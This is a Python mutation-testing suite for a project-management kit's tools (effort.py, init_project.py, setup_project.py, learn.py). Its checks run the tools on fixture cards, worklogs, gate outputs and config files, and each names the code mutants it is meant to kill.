    # ================= effort.py =================
    EF = new_project(work, "effmod")
    (EF / ".hermes/plans/cards").mkdir(parents=True, exist_ok=True)
    env0 = (EF / "tools/kit.env").read_text(encoding="utf-8")
    auto = env0.replace("EFFORT_WORKER=ultra", "EFFORT_WORKER=auto")
    put(EF, "tools/kit.env", auto)

    def eff(*a):
        return sh([py, "-I", "-B", "tools/effort.py", *a], cwd=EF)

    # kills effort.py:91 rows 4 (or->and in the docstring fallback), 62 (return 2), 109 (split(...)[1])
    rc, out = eff()
    check("effort.py with no arguments -> exit 2, the docstring's FIRST line and the usage line (a mutant that prints an empty first line, the second docstring line, or exits 3 fails)",
          rc == 2 and out.splitlines()[0].startswith("effort.py - which reasoning effort") and "usage: effort.py stage|card ID|queue" in out
          and "Traceback" not in out, out)

    # kills effort.py:79 row 46 (cmd == "card" and arg -> or)
    rc, out = eff("card")
    check("effort.py `card` without an id -> the usage line and exit 2, not a W0 line judged for the empty id", rc == 2 and "usage: effort.py" in out, out)

    MIN = ("# T-100 - minimal card\nStatus: TODO | Lane: ROTE | Depends: - | Module: - | Author decisions needed: none\n\n"
           "## GOAL\nx\n\n## OWNS\n- src/a.py\n\n## READ-ONLY\n- nothing else\n\n## STEPS\n| # | Command | Expected |\n|---|---|---|\n| 1 | `echo 1` | `1` |\n")
    put(EF, ".hermes/plans/cards/T-100.md", MIN)
    # kills effort.py:42 row 35 (steps += 2), :43 rows 11 (owns += 2) and 105 (and -> or), :33 row 56 (fb = 1)
    rc, out = eff("card", "T-100")
    check("effort.py card under EFFORT_WORKER=auto: one STEPS row, one OWNS line, no fence -> W4 medium with steps=1 fenced=0B owns=1 (a doubled STEP/OWNS counter, an OWNS count that also takes '-' lines of other sections, or fb starting at 1 changes the line)",
          rc == 0 and out.strip() == "EFFORT medium worker W4 T-100 ROTE within size (steps=1 fenced=0B owns=1)", out)

    # kills effort.py:49 row 16 (group(1) -> group(2): the E1 line names the card, not FAIL)
    put(EF, ".hermes/plans/WORKLOG.md", "\n## T-100 | 2026-11-08T10:00:00+0200 | FAIL | probe\nfiles: none\nfor author/architect: Q-001 Q-002\n")
    put(EF, ".hermes/plans/QUESTIONS.md", "ANSWER Q-001 2026-11-08 fixed\n")
    rc1, o1 = eff("stage")
    put(EF, ".hermes/plans/QUESTIONS.md", "ANSWER Q-001 2026-11-08 fixed\nANSWER Q-002 2026-11-08 also\n")
    rc2, o2 = eff("stage")
    check("effort.py stage: newest WORKLOG entry is a FAIL with two questions and one ANSWER -> E1 ultra naming that card (T-100); with both answered -> E4 medium at the default level",
          rc1 == 0 and o1.strip().startswith("EFFORT ultra architect E1 ") and "(T-100)" in o1
          and rc2 == 0 and o2.strip().startswith("EFFORT medium architect E4 "), (o1, o2))

    rc, out = eff("card", "T-999")
    check("effort.py card on an id that has no file -> W0 at the DEFAULT level and `card T-999 not found or empty` (the queue checks below judge such cards)",
          rc == 0 and out.strip() == "EFFORT medium worker W0 card T-999 not found or empty", out)

    FA = ("# T-101 - fence closed by a fence of the same char and length\nStatus: TODO | Lane: ROTE | Depends: - | Module: - | Author decisions needed: none\n\n"
          "## OWNS\n- src/a.py\n\n## STEPS\n| 1 | `echo a` | `a` |\n```bash\necho 1\necho 22\n```\n| 2 | `echo b` | `b` |\n")
    put(EF, ".hermes/plans/cards/T-101.md", FA)
    # kills effort.py:38 rows 21 (== -> !=) and 24 (>= -> <): a block closed by an equal fence must close, or the rest becomes fenced bytes
    rc, out = eff("card", "T-101")
    check("effort.py facts: a ``` block inside STEPS closed by an equal fence -> both STEPS rows count and the block is 15 fenced bytes (a mutant that never closes an equal fence, or needs a longer one, keeps the following row fenced: steps=1 fenced=... instead of steps=2 fenced=15B)",
          rc == 0 and out.strip() == "EFFORT medium worker W4 T-101 ROTE within size (steps=2 fenced=15B owns=1)", out)

    FB = ("# T-102 - a tilde fence line inside a backtick block\nStatus: TODO | Lane: ROTE | Depends: - | Module: - | Author decisions needed: none\n\n"
          "## OWNS\n- src/a.py\n\n## STEPS\n```bash\necho 1\n~~~\n| 1 | `x` | `1` |\n```\n")
    put(EF, ".hermes/plans/cards/T-102.md", FB)
    # kills effort.py:38 rows 20 (and -> or), 42 (== -> !=) and 50 (and -> or): a ~~~ line inside a ``` block must NOT close it
    rc, out = eff("card", "T-102")
    check("effort.py facts: a ~~~ line inside a ``` block does not close it -> the STEPS row after it stays fenced (steps=0 fenced=25B); a mutant that closes on a fence of another char, or on any long-enough fence line, turns it into a STEPS row",
          rc == 0 and out.strip() == "EFFORT medium worker W4 T-102 ROTE within size (steps=0 fenced=25B owns=1)", out)

    FC = ("# T-103 - fenced bytes in DRY-RUN PROOF do not count\nStatus: TODO | Lane: ROTE | Depends: - | Module: - | Author decisions needed: none\n\n"
          "## OWNS\n- src/a.py\n\n## STEPS\n```bash\necho 1\n```\n\n## DRY-RUN PROOF\n```\n" + "z" * 60 + "\n```\n")
    put(EF, ".hermes/plans/cards/T-103.md", FC)
    # kills effort.py:40 row 37 (len(ln) + 1 -> + 2): only the STEPS fence counts, one line of 7 bytes, the 61-byte DRY-RUN line adds nothing
    rc, out = eff("card", "T-103")
    check("effort.py facts: fenced bytes outside DRY-RUN PROOF count as len(line)+1 (a one-line STEPS fence -> fenced=7B) and a 61-byte DRY-RUN PROOF fence adds nothing",
          rc == 0 and out.strip() == "EFFORT medium worker W4 T-103 ROTE within size (steps=0 fenced=7B owns=1)", out)

    FD = "# T-104 - ten STEPS rows\nStatus: TODO | Lane: ROTE | Depends: - | Module: - | Author decisions needed: none\n\n## OWNS\n- src/a.py\n\n## STEPS\n| # | C | E |\n|---|---|---|\n" + "".join(f"| {i} | `e` | `{i}` |\n" for i in range(1, 11))
    put(EF, ".hermes/plans/cards/T-104.md", FD)
    # kills effort.py:65 row 92 (steps >= 10 -> 11)
    rc, out = eff("card", "T-104")
    check("effort.py card: exactly 10 STEPS rows and nothing else -> W3 ultra, 'steps=10 fenced=0B owns=1' (the >= 10 boundary; 11 would leave it a W4)",
          rc == 0 and out.strip() == "EFFORT ultra worker W3 T-104 is large (steps=10 fenced=0B owns=1): split it, else run it hard", out)

    FE = "# T-105 - exactly 4000 fenced bytes\nStatus: TODO | Lane: ROTE | Depends: - | Module: - | Author decisions needed: none\n\n## OWNS\n- src/a.py\n\n## STEPS\n```\n" + "abcdefghi\n" * 400 + "```\n"
    put(EF, ".hermes/plans/cards/T-105.md", FE)
    # kills effort.py:65 row 65 (fb >= 4000 -> 4001)
    rc, out = eff("card", "T-105")
    check("effort.py card: a STEPS fence of exactly 4000 bytes (400 lines of 9 chars) -> W3 ultra, 'fenced=4000B' (the >= 4000 boundary; 4001 would leave it a W4)",
          rc == 0 and out.strip() == "EFFORT ultra worker W3 T-105 is large (steps=0 fenced=4000B owns=1): split it, else run it hard", out)

    QUEUE = ("# QUEUE 2026-11-08\nChain: base=3 | T-100:+0 T-101:+0 | final=3\n\n## START BLOCK (paste once)\n"
             "```\nROLE: x\nLast line: QUEUE DONE\n```\nReturn line.\n")
    put(EF, ".hermes/plans/cards/QUEUE_2026-11-08.md", QUEUE)
    # kills effort.py:87 rows 32 (return 3), 33 (or -> and: a Traceback instead) and 82 (the ternary loses its `not`: the wrong message)
    rc, out = eff("block")
    check("effort.py `block` without --out on a queue that HAS a START BLOCK -> exit 3 and exactly 'block needs --out FILE' (a mutant returns 4, crashes on the None --out, or reports 'has no START BLOCK')",
          rc == 3 and out.strip() == "EFFORT none - block needs --out FILE", out)

    # kills effort.py:82 rows 74 (or -> and: 'no Chain: line' instead) and 80 (return 3 -> 4)
    rc, out = eff("queue", "nope.md")
    check("effort.py queue on a file that does not exist -> exit 3 and 'no queue file' (a mutant falls through to the 'no Chain: line' branch, or returns 4)",
          rc == 3 and "no queue file" in out and "no Chain: line" not in out, out)

    put(EF, ".hermes/plans/WORKLOG.md", "\n## T-100 | 2026-11-08T10:00:00+0200 | PASS | p\n## T-101 | 2026-11-08T10:00:00+0200 | PASS | p\n")
    # kills effort.py:90 row 34 (todo or ids -> todo and ids: an empty list and an IndexError)
    rc, out = eff("queue", ".hermes/plans/cards/QUEUE_2026-11-08.md")
    check("effort.py queue with an explicit file whose cards all have a WORKLOG entry -> exit 0 and the full line for the hardest of the ids (a mutant with `todo and ids` indexes an empty list)",
          rc == 0 and out.strip().startswith("EFFORT medium worker W4 queue QUEUE_2026-11-08.md, 2 card(s), hardest T-100: "), out)

    # kills effort.py:27 row 78 (and -> or: a blank line raises ValueError) and row 94 (split maxsplit 1 -> 2: a value holding '=' raises)
    put(EF, "tools/kit.env", auto.replace("TIMEOUT_S=900", "TIMEOUT_S=900\n\nNOTE=a=b"))
    rck1, ok1 = eff("stage")
    put(EF, "tools/kit.env", auto.replace("TIMEOUT_S=900", "TIMEOUT_S=900\n# note=1\n\n"))
    rck2, ok2 = eff("stage")
    put(EF, "tools/kit.env", auto)
    check("effort.py reads tools/kit.env line by line: 'KEY=a=b' keeps its '=', a blank line and a '#comment=1' line are skipped -> E4 medium twice and no Traceback (the unpacking mutants die here)",
          rck1 == 0 and rck2 == 0 and ok1.strip().startswith("EFFORT medium architect E4") and ok2.strip().startswith("EFFORT medium architect E4")
          and "Traceback" not in ok1 + ok2, (ok1, ok2))

    # ================= init_project.py =================
    # kills init_project.py:136 row 0 (return 2 -> 3)
    rc, out = ini()
    check("init_project.py with no target -> usage, a FIX line and exit 2 (a mutant returns 3)", rc == 2 and "FIX:" in out and "usage:" in out, out)

    notdir = work / "not_a_directory.txt"
    notdir.write_text("x\n", encoding="utf-8")
    # kills init_project.py:131 row 8 (return 2 -> 3)
    rc, out = ini("--check", str(notdir))
    check("init_project.py --check on a path that is not a directory -> exit 2 naming it (a mutant returns 3)", rc == 2 and "is not a directory" in out, out)

    # kills init_project.py:143 rows 23 (or -> and), 27 (80 -> 81), 28 (chr(13) -> chr(14)), 46 (chr(10) -> chr(11)), 48 (or -> and) and :145 row 54 (return 2 -> 3)
    r81, o81 = ini(str(work / "refuse_81"), "--name", "a" * 81)
    rnl, onl = ini(str(work / "refuse_nl"), "--owner", "a" + chr(10) + "b")
    rcr, ocr = ini(str(work / "refuse_cr"), "--owner", "a" + chr(13) + "b")
    check("init_project.py refuses --name of 81 chars, --owner holding LF and --owner holding CR -> exit 2 and REFUSED: for each, and writes nothing (mutants that miss the length, the LF or the CR test install instead)",
          r81 == 2 and rnl == 2 and rcr == 2 and all("REFUSED:" in o for o in (o81, onl, ocr))
          and not (work / "refuse_81").exists() and not (work / "refuse_nl").exists() and not (work / "refuse_cr").exists(), (o81, onl, ocr))

    # kills init_project.py:147 row 30 (parents=True -> False: the two missing parents) and 143 row 27 at its 80-char boundary
    rc, out = ini(str(work / "deep/nest/proj"), "--name", "a" * 80)
    check("init_project.py installs into a target whose two parent dirs do not exist (mkdir parents=True) and accepts a name of exactly 80 chars -> exit 0",
          rc == 0 and "INSTALLED into" in out and (work / "deep/nest/proj/tools/aw.py").is_file(), out)

    Q = work / "initcheck"
    rcq, oq = ini(str(Q), "--lang", "en")
    # kills init_project.py:148 row 9 (the `not` on the docs dir: a WARN on every install) and :105 row 35 (== -> != in the pick comprehension: 'matches docs/GUIDE.bg.md')
    rc1, c1 = ini("--check", str(Q))
    check("init_project.py install of a kit that HAS docs/GUIDE -> no 'WARN docs/' line, and --check on it -> exit 0, engine_diff=0 missing=0 and 'STATE .hermes/plans/GUIDE.md (edited after install)' (the installed guide is rendered, so it matches no raw guide)",
          rcq == 0 and "WARN docs/" not in oq and "INSTALLED into" in oq and rc1 == 0 and "engine_diff=0 missing=0" in c1
          and "(edited after install)" in c1 and "matches docs/GUIDE" not in c1, (oq[-200:], c1[-300:]))

    put(Q, ".hermes/plans/GUIDE.md", (KIT / "docs/GUIDE.en.md").read_bytes())
    # kills init_project.py:106 row 12 (pick[0] -> pick[1]: an IndexError when only one guide matches)
    rc2, c2 = ini("--check", str(Q))
    check("init_project.py --check on a project whose GUIDE.md is byte-identical to docs/GUIDE.en.md -> exit 0 and '(matches docs/GUIDE.en.md)' (a mutant indexes pick[1] and dies, or reports the bg guide)",
          rc2 == 0 and "(matches docs/GUIDE.en.md)" in c2, c2[-300:])

    n1 = int(c1.split("engine_same=")[1].split()[0]) if "engine_same=" in c1 else -1
    put(Q, "tools/aw.py", (Q / "tools/aw.py").read_bytes() + b"\n# drift\n")
    # kills init_project.py:95 row 34 (ok = == -> !=) and :97 row 17 (same += 2) and :100 row 50 (diff += 2)
    rc3, c3 = ini("--check", str(Q))
    n2 = int(c3.split("engine_same=")[1].split()[0]) if "engine_same=" in c3 else -2
    check("init_project.py --check after ONE engine file was changed: exit 1, 'DIFF tools/aw.py', engine_diff=1 and engine_same drops by exactly 1 (mutants that flip the comparison or double a counter change one of those numbers)",
          rc3 == 1 and "DIFF tools/aw.py" in c3 and "engine_diff=1" in c3 and n1 > 0 and n1 - n2 == 1, (n1, n2, c3[-200:]))

    (Q / "tools/effort.py").rename(Q / "tools/effort.py.off")
    (Q / "tools/kit.env").rename(Q / "tools/kit.env.off")
    # kills init_project.py:88 row 43 (missing += 2) and :84 row 15 (missing += 2 for a STATE file)
    rc4, c4 = ini("--check", str(Q))
    check("init_project.py --check with one ENGINE file and one STATE file gone -> exit 1, 'MISSING tools/effort.py', 'MISSING tools/kit.env' and missing=2 (a doubled counter says 3)",
          rc4 == 1 and "MISSING tools/effort.py" in c4 and "MISSING tools/kit.env" in c4 and "missing=2" in c4, c4[-300:])

    G = work / "guideproj"
    (G / ".hermes/plans").mkdir(parents=True, exist_ok=True)
    # kills init_project.py:180 row 52 (gdst.parent.mkdir exist_ok=True -> False: FileExistsError on the existing .hermes/plans)
    rg1, og1 = ini(str(G), "--lang", "en")
    gd = G / ".hermes/plans/GUIDE.md"
    check("init_project.py into a target that already has .hermes/plans and no GUIDE.md -> exit 0 and the guide written (mkdir with exist_ok=True; False raises FileExistsError)",
          rg1 == 0 and gd.is_file() and "INSTALLED into" in og1, (rg1, og1[-200:]))

    put(G, ".hermes/plans/GUIDE.md", gd.read_bytes() + b"\nEDITED-1\n")
    (G / "kit_stage/.hermes").mkdir(parents=True, exist_ok=True)
    # kills init_project.py:183 row 20 (!= -> ==: no staging at all), :187 row 41 (parents=True -> False: the missing 'plans' level) and :186 row 53 (dropping `not` skips the write)
    rg2, og2 = ini(str(G), "--lang", "en")
    kd = G / "kit_stage/.hermes/plans/GUIDE.md"
    check("init_project.py with an edited GUIDE.md -> a COLLISION line for .hermes/plans/GUIDE.md and the staged copy written under kit_stage/ where .hermes/ exists and plans/ does not (mutants skip the staging, fail on the missing level or never write the file)",
          rg2 == 0 and "COLLISION (merge by hand, backup first): .hermes/plans/GUIDE.md" in og2 and kd.is_file(), (rg2, og2[-300:]))

    kd.rename(G / "kit_stage/.hermes/plans/GUIDE.md.off")
    put(G, ".hermes/plans/GUIDE.md", gd.read_bytes() + b"\nEDITED-2\n")
    # kills init_project.py:187 row 10 (kd.parent.mkdir exist_ok True -> False: FileExistsError on the plans/ dir that is still there)
    rg3, og3 = ini(str(G), "--lang", "en")
    check("init_project.py when only kit_stage/.hermes/plans/GUIDE.md is gone and its directory is still there -> exit 0 and the file written again (mkdir exist_ok=True; False raises FileExistsError)",
          rg3 == 0 and kd.is_file(), (rg3, og3[-200:]))

    # ================= setup_project.py =================
    cfg = work / "gitconfig"
    cfg.write_text("[user]\n\tname = Test\n\temail = t@e.invalid\n", encoding="utf-8", newline="")
    senv = {"GIT_CONFIG_GLOBAL": str(cfg)}

    def setup(name, *extra):
        d = work / name
        d.mkdir(parents=True, exist_ok=True)
        return d, sh([py, "-B", SETUP, str(d), *extra], cwd=d, env=senv)

    # kills setup_project.py:12 rows 6 and 29 (the name argument), :27 row 2 (owner falls back to USERNAME), :24 row 3 (text=False: OWNER=b'Test'),
    #   :86 rows 4, 25, 26 ('git init: False'), :91 row 0 (the last line of the gate output), :94 row 7 (the second-to-last doctor line), :44 row 12 (init's second line)
    S1, (rcs, os1) = setup("setup_one", "plain_name")
    check("setup_project.py fresh install -> exit 0, 'PROJECT=plain_name  OWNER=Test', init's INSTALLED line, 'git init: True', 'GATE -> GATE OK count=', the LAST doctor line ('DOCTOR PASS', not the ratchet line above it) and the DONE banner",
          rcs == 0 and "PROJECT=plain_name  OWNER=Test  " in os1 and "INSTALLED into" in os1 and "git init: True" in os1
          and "GATE -> GATE OK count=" in os1 and "DOCTOR PASS warn=" in os1 and "DOCTOR OK ratchet:" not in os1
          and "DONE. plain_name is ready." in os1, (rcs, os1[-400:]))

    # kills setup_project.py:61 row 9 (dropping `not`: no IDEA.md at all), :85 row 16 (no git init), :83 row 19 (no .gitignore)
    idea = S1 / "IDEA.md"
    idea0 = idea.read_bytes() if idea.is_file() else b""
    env1 = (S1 / "tools/kit.env").read_bytes()
    check("setup_project.py fresh install writes IDEA.md with its template, tests/test_smoke.py, a .gitignore covering .env and a git repo",
          idea.is_file() and "write here, in your own words" in idea.read_text(encoding="utf-8") and (S1 / "tests/test_smoke.py").is_file()
          and (S1 / ".gitignore").is_file() and ".env" in (S1 / ".gitignore").read_text(encoding="utf-8") and (S1 / ".git").is_dir(), (idea0[:60],))

    # kills setup_project.py:41 row 1 (sys.exit(0) -> 1) and :40 row 21 (doctor[1] -> doctor[2]: IndexError)
    _, (rcs2, os2) = setup("setup_one", "plain_name")
    check("setup_project.py on an already-installed project -> exit 0, ALREADY INSTALLED plus the whole doctor output, and IDEA.md and tools/kit.env untouched (mutants exit 1 or raise IndexError)",
          rcs2 == 0 and "ALREADY INSTALLED" in os2 and "DOCTOR PASS warn=" in os2 and idea.read_bytes() == idea0
          and (S1 / "tools/kit.env").read_bytes() == env1, (rcs2, os2[-300:]))

    (work / "setup_tests/tests").mkdir(parents=True, exist_ok=True)
    # kills setup_project.py:54 row 28 (mkdir exist_ok=True -> False: FileExistsError on the tests dir the owner already has)
    _, (rcs3, os3) = setup("setup_tests")
    check("setup_project.py on a target that already has a tests/ dir -> exit 0 and DONE (mkdir exist_ok=True; False raises FileExistsError)",
          rcs3 == 0 and "DONE." in os3 and "Traceback" not in os3, (rcs3, os3[-300:]))


def section_gaps_mod2(work: Path):
    """Behaviour that a one-token change of learn.py, findings_lint.py, review_pack.py or worker_report.py could alter with the suite still green.
    Replays the survivors of wk/D2_learn.jsonl (45), wk/D2_findings.jsonl, wk/D2_review.jsonl and wk/D2_report.jsonl; every check names the rows it kills."""
    print("\n-- gaps, second series: learn.py, findings_lint.py, review_pack.py, worker_report.py")
    py = sys.executable
    LRN = str(KIT / "payload/tools/learn.py")
    FL = str(KIT / "payload/tools/findings_lint.py")
    RP = str(KIT / "payload/tools/review_pack.py")

    def put(P, rel, data):
        (P / rel).parent.mkdir(parents=True, exist_ok=True)
        (P / rel).write_bytes(data if isinstance(data, bytes) else data.encode("utf-8"))

    def fx(name):
        d = work / name
        (d / ".hermes/plans").mkdir(parents=True, exist_ok=True)
        return d

    def lrn(d, *more):
        return sh([py, "-I", "-B", LRN, str(d), *more], cwd=work)

    def last(out):
        return out.replace(os.sep, "/").strip().splitlines()[-1] if out.strip() else ""

    # ================= learn.py: repeated feedback (the AUTOMATED guard window) =================
    f = fx("d2_fb_above")
    put(f, ".hermes/plans/ARCHITECT_FEEDBACK.md",
        "AUTOMATED by the check runner\n## 2026-11-03 | F-001 | skips RED | OPEN\n- Seen: x\n## 2026-11-04 | F-002 | Skips RED | APPLIED\n")
    rc, out = lrn(f)
    # kills learn.py:170 rows 3 (window start -1 -> -2), 75 (the cited line becomes v[1]) and 88 (enumerate start 1 -> 2 shifts the window)
    check("learn.py: AUTOMATED on the line ABOVE the first repeated heading does not suppress it -> repeated-feedback citing ARCHITECT_FEEDBACK.md:2 and LEARN SUGGEST 1 (a window one line wider, or one read from the second entry, stays silent)",
          rc == 0 and last(out) == "LEARN SUGGEST 1" and "repeated-feedback | 'skips red' x2, ARCHITECT_FEEDBACK.md:2" in out
          and "unstable-card" not in out and "Traceback" not in out, out)

    a = fx("d2_fb_once")
    put(a, ".hermes/plans/ARCHITECT_FEEDBACK.md", "## 2026-11-03 | F-001 | lonely topic | OPEN\n")
    rc_a, o_a = lrn(a)
    b = fx("d2_fb_head")
    put(b, ".hermes/plans/ARCHITECT_FEEDBACK.md", "## 2026-11-03 | F-001 | apply AUTOMATED check | OPEN\n## 2026-11-04 | F-002 | apply AUTOMATED check | APPLIED\n")
    rc_b, o_b = lrn(b)
    c = fx("d2_fb_next")
    put(c, ".hermes/plans/ARCHITECT_FEEDBACK.md", "## 2026-11-03 | F-001 | same topic | OPEN\n- Seen: AUTOMATED by the check\n## 2026-11-04 | F-002 | same topic | APPLIED\n")
    rc_c, o_c = lrn(c)
    # kills learn.py:170 rows 70 (len(v) >= 2 and -> or: one entry fires), 88 (window starts below the heading) and 75, 85 (window read from the second entry)
    check("learn.py: repeated-feedback needs TWO entries with the same topic (one heading is silent) and an AUTOMATED word on the heading or the line after the first one suppresses it (a wider or shifted window fires, or fires on a single entry)",
          rc_a == 0 and rc_b == 0 and rc_c == 0 and "repeated-feedback" not in o_a + o_b + o_c and "Traceback" not in o_a + o_b + o_c, o_a + o_b + o_c)

    d = fx("d2_fb_after")
    put(d, ".hermes/plans/ARCHITECT_FEEDBACK.md", "## 2026-11-03 | F-001 | same topic | OPEN\n- Seen: x\nAUTOMATED by the check\n## 2026-11-04 | F-002 | same topic | APPLIED\n")
    rc, out = lrn(d)
    # kills learn.py:170 rows 95 (the window end takes v[1]) and 99 (end +1 -> +2): AUTOMATED two lines below the heading is outside the guard
    check("learn.py: the AUTOMATED guard reads the heading and exactly ONE line after it -> an AUTOMATED line two below the first heading still fires repeated-feedback citing line 1 (a window that reaches two lines down, or up to the second entry, goes silent)",
          rc == 0 and last(out) == "LEARN SUGGEST 1" and "repeated-feedback | 'same topic' x2, ARCHITECT_FEEDBACK.md:1" in out
          and "unstable-card" not in out and "empty-pass" not in out and "Traceback" not in out, out)

    # S-188 (AUD-180): learn.py reads the bullet shape `- AUD-NNN (SEV, ...): ... STATUS OPEN.` as a finding row (the old `AUD-NN | SEV` pipe shape stays); kills the `or re.match(...)` alternative and the `\bSTATUS` status alternative
    f = fx("s188_bullet")
    put(f, ".hermes/plans/AUDIT_LEDGER.md",
        "- AUD-901 (HIGH, MEASURED): bullet row, open. STATUS OPEN.\n- AUD-902 (LOW, MEASURED): bullet row, closed. STATUS FIXED.\nAUD-903 | HIGH | pipe row | OPEN | x\n")
    rc, out = lrn(f)
    check("learn.py (S-188): a bullet row `- AUD-901 (HIGH, ...) STATUS OPEN.` and a pipe row `AUD-903 | HIGH ... | OPEN` both reach open-severe (2 CRIT/HIGH OPEN, citing line 1); the bullet row `STATUS FIXED` is closed; no status-unreadable",
          rc == 0 and "open-severe | 2 CRIT/HIGH OPEN: AUD-901, AUD-903, AUDIT_LEDGER.md:1" in out and "status-unreadable" not in out and "Traceback" not in out, out)
    # ================= learn.py: ratchet lag (floor default, >= 10, last 12 lines, FAIL last line, newest first, 6 files) =================
    d = fx("d2_floor_default")
    put(d, ".aw/ratchet.json", "{}")
    put(d, ".hermes/plans/gate_output/g.txt", "GATE OK count=10\n")
    rc, out = lrn(d)
    # kills learn.py:111 row 7 (the min_tests default 0 -> 1) and :122 row 120 (the message reads best[1] instead of best[0])
    check("learn.py: a ratchet.json without min_tests defaults the floor to 0 -> ratchet-lag fires for a measured 10 with 'floor 0 vs measured 10 in g.txt' (a default of 1 leaves it 9 short and silent)",
          rc == 0 and last(out) == "LEARN SUGGEST 1" and "ratchet-lag | floor 0 vs measured 10 in g.txt" in out
          and "hot-file" not in out and "Traceback" not in out, out)

    a = fx("d2_floor_9")
    put(a, ".aw/ratchet.json", '{"min_tests": 0}')
    put(a, ".hermes/plans/gate_output/g.txt", "GATE OK count=9\n")
    rc_a, o_a = lrn(a)
    b = fx("d2_floor_10")
    put(b, ".aw/ratchet.json", '{"min_tests": 0}')
    put(b, ".hermes/plans/gate_output/g.txt", "GATE OK count=10\n")
    rc_b, o_b = lrn(b)
    # kills learn.py:121 row 16 (>= 10 -> >= 11)
    check("learn.py: ratchet-lag needs measured - floor >= 10 -> a measured 9 is silent and a measured 10 fires (the >= 11 mutant leaves the boundary case silent)",
          rc_a == 0 and "ratchet-lag" not in o_a and rc_b == 0 and "ratchet-lag | floor 0 vs measured 10 in g.txt" in o_b, o_a + o_b)

    a = fx("d2_tail_13")
    put(a, ".aw/ratchet.json", '{"min_tests": 0}')
    put(a, ".hermes/plans/gate_output/g.txt", "GATE OK count=50\n" + "\n".join(["pad"] * 12) + "\n")
    rc_a, o_a = lrn(a)
    b = fx("d2_tail_12")
    put(b, ".aw/ratchet.json", '{"min_tests": 0}')
    put(b, ".hermes/plans/gate_output/g.txt", "GATE OK count=50\n" + "\n".join(["pad"] * 11) + "\n")
    rc_b, o_b = lrn(b)
    # kills learn.py:116 row 37 (the tail slice -12 -> -13): a count line 13 lines above the end must stay unseen
    check("learn.py: ratchet-lag reads the last 12 lines of a gate file -> a count line 13 lines above the end is invisible, the same line 12 above it is found (a -13 slice reports 50 on the first fixture)",
          rc_a == 0 and "ratchet-lag" not in o_a and rc_b == 0 and "ratchet-lag | floor 0 vs measured 50 in g.txt" in o_b, o_a + o_b)

    d = fx("d2_gate_fail")
    put(d, ".aw/ratchet.json", '{"min_tests": 0}')
    put(d, ".hermes/plans/gate_output/g.txt", "GATE FAIL count=50 min=0\n")
    rc, out = lrn(d)
    # kills learn.py:118 row 51 (and -> or: a FAIL last line is accepted)
    check("learn.py: a gate file whose LAST line holds FAIL is not a passing measurement, even when it carries count=50 -> no ratchet-lag (an `or` there reports 50)",
          rc == 0 and "ratchet-lag" not in out and "Traceback" not in out, out)

    a = fx("d2_two_gates")
    put(a, ".aw/ratchet.json", '{"min_tests": 0}')
    put(a, ".hermes/plans/gate_output/old.txt", "GATE OK count=20\n")
    put(a, ".hermes/plans/gate_output/new.txt", "GATE OK count=40\n")
    t0 = time.time()
    os.utime(a / ".hermes/plans/gate_output/old.txt", (t0 - 100, t0 - 100))
    os.utime(a / ".hermes/plans/gate_output/new.txt", (t0, t0))
    rc_a, o_a = lrn(a)
    b = fx("d2_seven_gates")
    put(b, ".aw/ratchet.json", '{"min_tests": 0}')
    for i in range(6):
        put(b, ".hermes/plans/gate_output/n%d.txt" % i, "GATE OK\n")
        os.utime(b / (".hermes/plans/gate_output/n%d.txt" % i), (t0 - i, t0 - i))
    put(b, ".hermes/plans/gate_output/z.txt", "GATE OK count=50\n")
    os.utime(b / ".hermes/plans/gate_output/z.txt", (t0 - 100, t0 - 100))
    rc_b, o_b = lrn(b)
    # kills learn.py:115 rows 104 (reverse sort) and 113 (the [:6] cap)
    check("learn.py: the newest gate file is measured first and only the 6 newest are read -> 'in new.txt' and never old.txt, and a count in the 7th (oldest) of seven files stays unseen (an ascending sort names old.txt, a [:7] cap reports 50)",
          rc_a == 0 and "ratchet-lag | floor 0 vs measured 40 in new.txt" in o_a and "old.txt" not in o_a
          and rc_b == 0 and "ratchet-lag" not in o_b, o_a + o_b)

    if shutil.which("git"):
        d = fx("d2_stale")
        put(d, ".hermes/plans/gate_output/g.txt", "GATE OK\n")
        for n in ("a", "b", "c", "d"):
            put(d, n + ".py", "x = 1\n")
        sh(["git", "init", "-q"], cwd=d)
        sh(["git", "add", "a.py", "b.py", "c.py", "d.py"], cwd=d)
        t0 = time.time()
        os.utime(d / ".hermes/plans/gate_output/g.txt", (t0, t0))
        for n in ("a", "b", "c"):
            os.utime(d / (n + ".py"), (t0 + 50, t0 + 50))
        os.utime(d / "d.py", (t0 + 2.5, t0 + 2.5))
        rc, out = lrn(d)
        # kills learn.py:132 rows 55 (the +2 s tolerance -> +3: d.py drops out) and 44 (the e.g. slice [:3] -> [:4]: d.py is named)
        check("learn.py: the stale-gate tolerance is 2 s -> a tracked file 2.5 s newer than the newest gate output is one of FOUR, and the evidence names only the first three (a 3 s tolerance finds three; a [:4] slice prints d.py)",
              rc == 0 and last(out) == "LEARN SUGGEST 1"
              and "stale-gate | 4 tracked file(s) newer than the newest gate output, e.g. a.py, b.py, c.py |" in out and "d.py" not in out, out)
    else:
        skip("learn.py: the stale-gate tolerance is 2 s and the evidence names three of four", "no git on PATH")

    # ================= learn.py: hot files =================
    a = fx("d2_hot3")
    put(a, ".hermes/plans/WORKLOG.md", "\n".join(["- Files: app/x.py"] * 3) + "\n")
    rc_a, o_a = lrn(a)
    b = fx("d2_hot6")
    put(b, ".hermes/plans/WORKLOG.md", "\n".join(["- Files: app/x.py"] * 6) + "\n")
    rc_b, o_b = lrn(b)
    # kills learn.py:158 row 8 (+= 1 -> += 2: three mentions read as six and fire)
    check("learn.py: hot-file needs 6 mentions of one path -> three `- Files:` lines are silent and six fire with 'app/x.py touched in 6 worklog entries' (a doubled counter fires on the three)",
          rc_a == 0 and "hot-file" not in o_a and rc_b == 0 and "hot-file | app/x.py touched in 6 worklog entries" in o_b, o_a + o_b)

    d = fx("d2_hot4")
    put(d, ".hermes/plans/WORKLOG.md", "\n".join(["- Files: a.py b.py c.py d.py"] * 6) + "\n")
    rc, out = lrn(d)
    # kills learn.py:159 row 107 (the top-three slice [:3] -> [:4])
    check("learn.py: at most THREE hot files are reported -> four paths with six mentions each give LEARN SUGGEST 3 and d.py is never named (a [:4] slice reports four and names it)",
          rc == 0 and last(out) == "LEARN SUGGEST 3" and "hot-file | a.py touched in 6 worklog entries" in out and "d.py" not in out, out)

    d = fx("d2_hot9")
    hidden = "- Files: " + " ".join([".hermes/h%d.md" % i for i in range(1, 7)])
    put(d, ".hermes/plans/WORKLOG.md", "\n".join([hidden] * 7 + ["- Files: a.py b.py c.py"] * 6) + "\n")
    rc, out = lrn(d)
